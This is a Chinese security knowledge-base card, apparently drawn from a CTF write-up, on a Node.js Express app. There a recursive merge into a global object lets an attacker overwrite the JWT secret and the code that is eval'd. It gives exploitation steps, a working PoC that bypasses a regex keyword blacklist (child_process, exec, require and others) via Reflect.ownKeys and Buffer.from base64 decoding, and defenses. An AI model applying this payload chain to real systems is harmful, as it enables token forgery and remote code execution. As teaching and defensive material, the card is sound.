---
id: web-nodejs-merge-mass-assignment-jwt-secret-eval-code-reflect-bypass
title: Node.js 递归 merge 批量赋值覆盖 JWT secretKey 与 eval 代码：Reflect.ownKeys 找 eval/Buffer + base64 绕过黑名单
type: scenario
domain: web
path: web/nodejs
technique: nodejs-merge-mass-assignment-jwt-secret-eval-reflect-ownkeys-bypass
tags:
- nodejs
- express
- mass-assignment
- jwt
- eval
- waf-bypass
- reflect
- base64
- ctf
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1125
  verified_at: '2026-12-13T06:46:17+08:00'
  notes: 已对照原文与23张图片核对；merge/check 正则与 eval(tmp_user.code)、jwt.verify(tmp_user.secretKey) 源码逐字一致；本机 Node 20 验证 Object.values(Buffer) 索引1为 Buffer.from 且 base64 解码可用；图16/17 显示 payload 与 flag
url: /docs/web/nodejs/web-nodejs-merge-mass-assignment-jwt-secret-eval-code-reflect-bypass/
draft: false
kb_aliases:
- merge 覆盖 JWT secretKey
- 批量赋值注入 eval 代码
- Reflect.ownKeys 找 eval
- Buffer.from base64 eval 绕过
- 全局对象 secretKey 覆盖
---

## 一句话结论

Express 应用把请求体递归 `merge` 进一个全局 `tmp_user` 对象，而 JWT 校验密钥取自 `tmp_user.secretKey`、根路由又执行 `eval(tmp_user.code)` 时，攻击者可在 `/login` 提交 `{"secretKey":"已知值","code":"<payload>"}` 同时污染 JWT 密钥与待执行代码；用 `Reflect.get(global, Reflect.ownKeys(global).find(x=>x.includes('eva')))` 取得 `eval`、用 `Buffer.from(base64,'base64').toString()` 解码命令，即可绕过禁止 `eval`/`process`/引号/中括号/加号的正则黑名单。

## 原理

- **批量赋值**：`merge(a, b)` 递归遍历 `for (var c in b)` 并把 `b[c]` 写入 `a[c]`（仅用 `check()` 过滤字符串内容）。`tmp_user` 是模块级全局对象，`/login` 调用 `merge(tmp_user, req.body)`，因此请求体里的任意键（`secretKey`、`code`、`username`、`password`）都会成为 `tmp_user` 的属性。
- **JWT 密钥被覆盖**：`authenticateToken` 在 `tmp_user.secretKey == undefined` 时随机生成密钥，但攻击者已通过 merge 把 `secretKey` 设为已知值；随后 `jwt.verify(token, tmp_user.secretKey)` 使用该值，攻击者可用同一密钥 `jwt.sign({username:'admin'}, secretKey)` 伪造任意 token。
- **eval 代码注入**：通过 JWT 校验后，根路由执行 `eval(tmp_user.code)`；`code` 同样来自 merge，因而可控。
- **正则黑名单**：`check()` 用 `/const|var|let|return|subprocess|Array|constructor|load|push|mainModule|from|buffer|process|child_process|main|require|exec|this|eval|while|for|function|hex|char|base|"|'|\\|\[|\+|\*/ig` 拒绝含关键字/字符的字符串，因此 payload 不能直接写 `eval(...)`、`process`、`require`、引号、中括号或 `+`。
- **Reflect 动态取属性**：`Reflect.get(obj, key)` 等价于 `obj[key]` 但不出现方括号；`Reflect.ownKeys(global).find(x => x.includes('eva'))` 在运行时找到全局属性名 `eval`（源码只写 `'eva'`，不命中 `eval` 关键字），`Reflect.get(global, ...)` 即取得 eval 函数。
- **Buffer 与 base64 解码**：同样用 `Reflect.ownKeys(global).find(x=>x.startsWith('Buf'))` 找 `Buffer`，`Reflect.get(Object.values(Buffer), 1)` 取静态方法（`from`），`from(base64, 'base64').toString()` 在运行时解码出真正的 JS 代码（如加载 `child_process` 执行命令）。`'ba'.concat('se64')` 避免出现被禁的 `base` 子串。
- **为什么可行**：黑名单只匹配源码字符串；`Reflect`、`Object.values`、`find`、`startsWith`、`includes`、`concat` 这些反射/字符串运算在运行时还原出被禁属性名与编码参数，eval 最终执行的是解码后的字符串。

## 触发条件

- Express/Node 应用把用户可控对象递归 merge 进全局/模块级配置对象，且该对象承载安全敏感字段（JWT 密钥、待 eval 代码、权限标志等）。
- JWT 密钥从可变对象读取，未使用独立不可变常量或密钥管理。
- 存在 `eval`/`new Function`/`vm` 等动态执行入口，且执行内容可从 merge 覆盖的对象中取得。
- 前置过滤是正则字符串黑名单，未做 AST/白名单校验；Node 全局对象上 `eval`、`Buffer` 可访问。

## 利用步骤

1. 读源码确认 `merge(tmp_user, req.body)` 可写入任意键，且 `secretKey`、`code` 后续被 JWT 与 eval 使用。
2. 在 `/login` 提交 `{"secretKey":"123","code":"<反射构造的 payload>","username":"admin","password":"admin"}`；即使登录失败，merge 已完成。
3. 用 `secretKey` 伪造 JWT：`jwt.sign({username:'admin'}, '123')`，带在 `Authorization` 头访问根路由。
4. payload 通过 `Reflect.ownKeys(global)` 找到 `eval`、通过 `Buffer.from(base64,'base64')` 解码命令代码并执行；命令输出可写到静态目录（如 `public/login.js`）再访问回显。
5. 若黑名单包含 `Reflect` 或 `global`，改用其它全局函数/原型链路径；若 eval 被限制，改用 `Function`/`vm` 等运行时取用的构造器。

## PoC

```javascript
// 1) 污染全局对象（/login 请求体，check 只校验字符串内容）
const body = {
  secretKey: "123",
  code: "Reflect.get(global, Reflect.ownKeys(global).find(x=>x.includes('eva')))(" +
        "Reflect.get(Object.values(Reflect.get(global, Reflect.ownKeys(global).find(x=>x.startsWith('Buf')))),1)(" +
        "`<BASE64_PAYLOAD>`,`ba`.concat(`se64`)).toString())",
  username: "admin",
  password: "admin"
};

// 2) 用覆盖后的密钥伪造 JWT
const jwt = require('jsonwebtoken');
const token = jwt.sign({ username: 'admin' }, '123');

// 3) 带 token 访问根路由触发 eval
// GET / Authorization: <token>
```

说明：`<BASE64_PAYLOAD>` 为实际命令代码的 base64（编码时避免 `>` 等会被黑名单/传输改写的字符，可用 `tee` 写文件代替重定向）。

## 变体与关联

- **原型链污染版 JWT 密钥**：通过 `__proto__`/`constructor.prototype` 污染配置对象再伪造 token，见 [[web-nodejs-prototype-pollution-deepmerge-depth-jwt-secret]]。
- **批量赋值提权**：merge 注入 `isAdmin` 等权限字段，见 [[web-nodejs-merge-proto-filter-mass-assignment-isadmin]]。
- **JS 关键字黑名单通用绕过**：拼接/模板/十六进制/Unicode/base64/fromCharCode 等构造，见 [[web-nodejs-js-keyword-regex-string-construction-bypass]]；本卡是 Reflect.ownKeys + Buffer.from 的具体组合。
- **vm 沙箱内的 Reflect 绕过**：见 [[binary-pwn-sandbox-escape-nodejs-vm-waf-reflect-ownkeys-bypass]]。
- **边界**：若 merge 对键名做白名单、或 `secretKey` 为不可变常量/每次请求重新生成，则无法覆盖；若 eval 前对 code 做 AST 校验，反射构造也会被识别。

## 检测与防御

- 禁止把请求体递归 merge 进全局对象；使用显式字段取值与类型校验（allowlist），不要允许修改 `secretKey`、`code` 等敏感键。
- JWT 密钥必须来自不可变的密钥管理，不得由请求可写对象承载；校验与签发使用同一固定密钥。
- 移除 eval；必须使用时用 AST 白名单/沙箱隔离，不要依赖正则黑名单。
- 检测：请求体出现 `secretKey`、`code`、`Reflect.ownKeys`、`Buffer.from`、`base64` 等异常字段；JWT 密钥在运行期变化；登录失败后立即出现伪造 token 的请求。
